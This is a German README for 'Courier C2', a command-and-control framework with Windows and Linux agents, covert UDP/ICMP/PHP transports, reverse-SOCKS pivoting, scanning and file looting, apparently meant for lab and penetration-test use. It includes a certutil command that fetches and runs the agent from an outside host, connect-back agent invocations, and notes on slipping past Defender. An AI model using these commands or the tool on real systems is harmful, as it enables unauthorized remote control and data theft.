# Courier C2

Kleiner, eigenständiger Command-and-Control-Server für Lab- und Prüfungsumgebungen
(HTB/OSCP-Stil) mit **Web-UI** und **Terminal-Client**. Der Agent spricht ein eigenes
Datagramm-Protokoll über **UDP**, **ICMP** oder einen **PHP-Webproxy** — es gibt keinen
festen TCP-Steuerkanal und kein `nc`.

![Web-UI mit Session](docs/screenshot.png)

> Ausschließlich für autorisierte Tests. Alles läuft unverschlüsselt bzw. mit
> selbstsigniertem Zertifikat; kein Update-Mechanismus, keine Persistenz.

## Funktionen

| Bereich | Umfang |
|---|---|
| Transporte | UDP (Default 8443/udp), ICMP (kein Port, `IcmpSendEcho`/Raw-Socket), PHP-Webproxy (GET/POST-Mailbox auf beliebigem Webspace) |
| Agenten | Windows x64/x86 (`cr.exe`, `cr_x86.exe`, ConPTY + Pipe-Fallback), Linux (`crl`, PTY) |
| Steuerung | Web-UI im Browser, Terminal-Client (`courier-cli`, TLS), beides mit identischen Rechten |
| Shell | echter PTY/ConPTY-Stream (Echo, Strg-C, Tab, Farben), Strg-] trennt |
| Dateien | Upload/Download mit FNV64-Prüfsumme, atomarem Schreiben, Größenlimit |
| Pivot | Reverse-SOCKS5 und TCP-Port-Forwarding aus der UI oder dem CLI |
| Aufklärung | TCP-CONNECT-Scan über den Agenten, Live-Ergebnisse |
| Protokoll | typisierte Frames, Token-Handshake, Sequenzen/ACK-Fenster, Retransmit, Heartbeat, Stream-Multiplexing |
| Metadaten | Hostname, Benutzer, OS, Architektur je Session |

## Architektur

```
                    ┌──────────────────────────┐
   Browser ───HTTP──┤  Web-UI  (aiohttp, Token)│
                    │                          │
   CLI ─────TLS─────┤  Kontrollkanal (Token)   ├── Hub ── Sessions/Streams/Pivot
                    └────────────┬─────────────┘
                                 │ Frames
                    ┌────────────┴─────────────┐
                    │ UDP │ ICMP │ PHP-Proxy   │
                    └────────────┬─────────────┘
                                 │
                            Agent (cr.exe / crl)
                                 │
                      cmd.exe / bash (PTY-Stream),
                      TCP-Streams (Pivot/Scan), Dateien
```

Alle drei Transporte tragen dasselbe Frame-Format; die Wahl ändert nur die Hülle.
`hub.py` kennt keine UI — Web und CLI sind austauschbare Clients.

### Frame-Format (v2)

```
"CR" | Typ | Stream-ID | Flags | Sequenz | ACK | Tag | Länge | Nutzlast (≤1200 B)
```

- `HELLO` mit Version, Zufalls-ID und Metadaten → Antwort `HELLO_ACK` mit Token.
- Ab dann muss jeder Frame `Tag = FNV1a(Token ‖ Sequenz)` tragen.
- Sequenzen je Richtung, `ACK` unsequenziert, Fenster 8, Retransmit 6×300 ms.
- `OPEN/OPENOK/OPENERR/STREAM/CLOSE` multiplexen Streams (Kind `pty` oder `tcp`).
- PING/PONG alle 1,5 s (UDP) bzw. 0,6 s (ICMP); 12 s ohne PONG = Re-Handshake.

## Voraussetzungen

- C2: Python ≥ 3.10, `aiohttp`, `openssl` (Zertifikat), root nur für ICMP
- Bauen: `gcc`, `gcc-mingw-w64-x86-64`, `gcc-mingw-w64-i686`
- Ziel: Windows 10/11 oder Server (UDP/ICMP/HTTP-Netzwerk), Linux mit `bash`

## Installation

```bash
git clone <repo-url> courier-c2 && cd courier-c2
python3 -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt

payloads/build_courier.sh           # Windows-Agent  -> payloads/dist/cr.exe, cr_x86.exe
payloads/build_courier_linux.sh     # Linux-Agent    -> payloads/dist/crl
```

Die fertigen Binaries liegen bereits unter `payloads/dist/`; die Build-Skripte
reproduzieren sie. Beim ersten Start erzeugt der C2 ein selbstsigniertes Zertifikat
für den CLI-Kanal unter `data/` (Key `0600`, per `.gitignore` ausgeschlossen).

## Schnellstart

```bash
# 1) UDP (Standard, einfachster Einstieg)
python3 -m payloads.c2.run --port 8443 --ui 8787 --token <token>
# 2) ICMP (kein Port am C2, root nötig)
sudo python3 -m payloads.c2.run --transport icmp --ui 8787 --token <token>
# 3) PHP-Webproxy (siehe unten)
python3 -m payloads.c2.run --transport php \
  --php-url http://<host>/rev/rev.php --php-key <key> --token <token>
```

Der Start druckt Token, UI-URL, CLI-Befehl und Agent-Aufruf. Ohne `--token` wird ein
zufälliges erzeugt. UI und CLI-Kanal binden standardmäßig nur an `127.0.0.1`.

Wichtige Flags:

| Flag | Zweck |
|---|---|
| `--transport udp|icmp|php` | Transportart |
| `--port`, `--bind` | UDP-Port und Bind-Adresse für Agenten |
| `--ui`, `--ui-bind` | UI-Port/Adresse |
| `--control-port`, `--control-bind` | CLI-Kanal (`0` = aus) |
| `--control-cert`, `--control-key`, `--no-tls` | eigenes Zertifikat / TLS aus |
| `--loot` | Ablage für Downloads |
| `--token` | festes Token (sonst zufällig) |

## Agenten

| Ziel | Aufruf |
|---|---|
| Windows, UDP | `cr.exe <C2-IP> 8443` |
| Windows, ICMP | `cr.exe -i <C2-IP>` |
| Windows, PHP-Proxy | `cr.exe -w http://<host>/rev/rev.php <key>` |
| Linux, alle Varianten | `./crl <IP> 8443` · `./crl -i <IP>` · `./crl -w <url> <key>` |

Verhalten: keine Fenster (`ShowWindow(hide)`), Start im Benutzerprofil, Connect-Retry
(HELLO alle 2 s, max. 2 min), automatischer Re-Handshake nach Funkstille.
`CR_PIPES=1` erzwingt Pipes statt ConPTY (alte Builds, Wine), `CR_DEBUG=1` schaltet
Diagnoseausgaben auf stderr.

Beispielhafter Transfer auf ein Windows-Ziel:

```cmd
certutil -urlcache -f http://<host>/rev/cr.exe C:\Users\Public\cr.exe
C:\Users\Public\cr.exe -w http://<host>/rev/rev.php <key>
```

## Bedienung: Web-UI

`http://127.0.0.1:8787/?token=<token>` (Token wird als Cookie gesetzt). Tab-Übersicht:

- **Sessions** – Liste mit Adresse, Benutzer, OS, Architektur, Idle-Zeit; „beenden“ trennt.
- **Terminal** – PTY der gewählten Session, Tasten gehen direkt durch; „PTY zu“/Strg-] beendet nur den Stream.
- **Dateien** – Download (schreibt zusätzlich nach `loot/`), Upload mit Prüfsumme.
- **Pivot** – Reverse-SOCKS starten/stoppen, Forward-Regeln anlegen/löschen.
- **Scan** – CONNECT-Scan, `hosts` als Liste, `ports` als `22,80,8000-8100`.
- **Agent** – Binaries und Startbefehle zum Kopieren.

Die Verb-Zeile darüber führt Shell-lose Befehle aus (`pwd`, `ls`, `cat`, `whoami`, `ps`,
`x <cmd>`); unbekannte Eingaben laufen als `x …`. Alles arbeitet relativ zum
Arbeitsverzeichnis des Agenten.

## Bedienung: Terminal-Client

Gleiche Rechte wie die UI, ohne Browser — auch von anderen Lab-Rechnern:

```bash
python3 -m payloads.c2.cli --token <token>                              # lokal
python3 -m payloads.c2.cli --host <ip> --ca data/control.pem --token <t>  # remote
python3 -m payloads.c2.cli --token <t> --exec 'sessions; use <id>; verb x id -un'
```

Kommandos: `sessions`, `use <id>`, `shell`, `verb <x>`/`! <x>`, `get`, `put`,
`socks on|off|status`, `fwd list|add|del`, `scan`, `kill`, `exit`. Bei genau einer
Session wird automatisch gewählt. Downloads gehen lokal nach `--loot` (Default `loot-cli/`),
nicht auf den Server. Strg-] verlässt die Shell.

Für Remote-Betrieb den Kanal bewusst öffnen:
```bash
python3 -m payloads.c2.run --control-bind 0.0.0.0 --token <token>
```
Damit schützen nur Token und TLS; Zertifikat ist selbstsigniert, `--ca` prüft die Kette
(ohne Hostnamen), `--insecure` prüft nichts.

## Pivot

Der Zielkontakt entsteht **im Agent-Netz** — der C2 braucht keine Route dorthin.

```
socks on 1080          # in der UI „starten“ oder im CLI
proxychains4 -q nmap -sT -Pn 10.10.10.5
# ~/.proxychains/proxychains.conf: socks5 127.0.0.1 1080

fwd add 0 10.10.10.5:445   # lokaler Port -> 10.10.10.5:445
fwd list
fwd del <port>
```

Streams sind auf 64 begrenzt, das Frame-Fenster (8) wirkt als Flusskontrolle.
Für schnelle Scans lieber den eingebauten `scan` nutzen (kein nmap am Ziel nötig).

## Dateien

- Download: UI „Dateien“ oder CLI `get <pfad> [lokal]`; Ablage serverseitig in `loot/`.
- Upload: UI-Formular oder CLI `put <lokal> [remote]`; Prüfsumme wird beidseitig geprüft,
  unvollständige Transfers bleiben als `.crpart` liegen.
- Grenzen: 64 MB je Datei, ein Download gleichzeitig je Session, Pfad relativ zum
  Agent-Arbeitsverzeichnis, Leerzeichen in Namen sind unsauber.

## PHP-Webproxy

Für Ziele ohne erreichbaren Port und ohne ICMP: der Agent spricht nur HTTP mit einem
beliebigen Webspace, der C2 holt dort ab. Kein Listener am Ziel, kein VPN nötig.

1. `payloads/php/rev.php` nach z. B. `http://<host>/rev/rev.php` legen.
2. Unterordner `q/` **beschreibbar** machen (Script legt ihn an, sonst `chmod 777 q`).
3. Key erzeugen: `openssl rand -hex 16` (16–64 Hexzeichen), geheim halten.
4. C2: `--transport php --php-url <url> --php-key <key>`.
5. Agent: `cr.exe -w <url> <key>` bzw. `./crl -w <url> <key>`.

Das Script ist eine reine Mailbox mit zwei Warteschlangen je Agent (`up`/`down`),
Lock-Dateien, Long-Poll bis 25 s und einer Rücksetz-Aktion (`a=clear`), die alte Frames
nach einem Agent-Neustart verwirft. Der Agent spricht HTTP/1.0 und dekodiert zusätzlich
`chunked`, damit auch Webspace funktioniert, der das `Content-Length` aus dem Script
verwirft; Retransmits laufen angepasst an die HTTP-Latenz (2 s, 10 Versuche).
Läuft ab PHP 7.4.

Grenzen: nur `http://`, Latenz im Sekundenbereich, Shared Hosting erlaubt wenige parallele
PHP-Prozesse. Für Tempo UDP nehmen; für unauffällige Ziel-URLs den Proxy.

## Tests

Selbsttest gegen einen laufenden C2 (prüft Verb, Transfer, SOCKS, Forward, Scan):

```bash
python3 tests/c2_check.py --token <token>                    # lokal
python3 tests/c2_check.py --host <ip> --ca data/control.pem --token <t>
```

Ausgabe endet mit `ERGEBNIS: {...}` und Exit-Code 0 nur bei vollständigem Erfolg.

## Fehlersuche

| Symptom | Ursache / Abhilfe |
|---|---|
| UI `401` | Token fehlt/anders — URL mit `?token=` neu öffnen |
| keine Session | falscher Port/URL, Egress blockiert; `Test-NetConnection <ip> -Port 8443` prüfen |
| Session nach 30 s weg | kein PONG (NAT/Firewall), Transport wechseln |
| `OPENERR` | Zielport zu, SID belegt, PTY-Start fehlgeschlagen |
| Agent startet nicht | falsches Argument, Defender/AppLocker, `CR_PIPES=1` probieren |
| CLI-Zertifikatsfehler | `--ca data/control.pem` oder `--insecure` |
| PHP: `full` | Queue-Rückstau, `q/` leeren, Agent-Intervall prüfen |
| PHP: nichts kommt an | Rechte auf `q/`, `short_open_tag`, ModSecurity, 404 prüfen |
| PHP: Befehle ohne Wirkung | alte Queue/Agenten: Agent neu starten (Handshake räumt `down`), `rev.php` aktuell halten |
| Download 502 | Pfad falsch/gesperrt oder Zeitüberschreitung |

## Sicherheit

- Token schützt UI **und** CLI-Kanal; UI/CLI binden standardmäßig lokal.
- CLI-Kanal spricht TLS mit selbstsigniertem Zertifikat (`data/control.pem`, Key `0600`).
- Der PHP-Key ist der einzige Schutz der Mailbox — lang und geheim halten, `q/` regelmäßig leeren.
- Keine Signatur, keine Persistenz, keine Selbstverteidigung: der Agent ist absichtlich klein.
- Gegenüber Defender unauffällig, weil selbst kompiliert und ohne PowerShell.

## Grenzen

- Ein Download je Session, Dateien ≤ 64 MB, Streams ≤ 64, Fenster 8 Frames.
- ICMP ≈ 5 Frames/s, PHP im Sekundenbereich — große Dateien nur über UDP.
- IPv4 only, keine Wiederverbindung nach Agent-Update, keine Multi-User-Trennung.
- UI ohne TLS; für Exposition Reverse-Proxy davorsetzen.

## Aufbau des Repos

```
payloads/c2/                      Server: Proto, Hub, Pivot, Web-UI, Kontrollkanal, CLI
payloads/php/                     Proxy-Mailbox für den Webtransport
payloads/src/                     Agenten-Quellen (Windows/Linux)
payloads/dist/                    fertige Agenten (`cr.exe`, `cr_x86.exe`, `crl`)
payloads/build_courier*.sh        Build-Skripte
docs/C2.md                        technische Details, Protokoll, Betrieb
tests/c2_check.py                 Ende-zu-Ende-Selbsttest
```

## Lizenz

MIT — siehe [LICENSE](LICENSE). Alle Binaries unter `payloads/dist/` sind selbst gebaut.

## Disclaimer

Gebaut zum Lernen und für autorisierte Prüfungen. Keine Garantie auf Vollständigkeit oder
Detektionsfreiheit; vor produktivem Einsatz selbst testen.
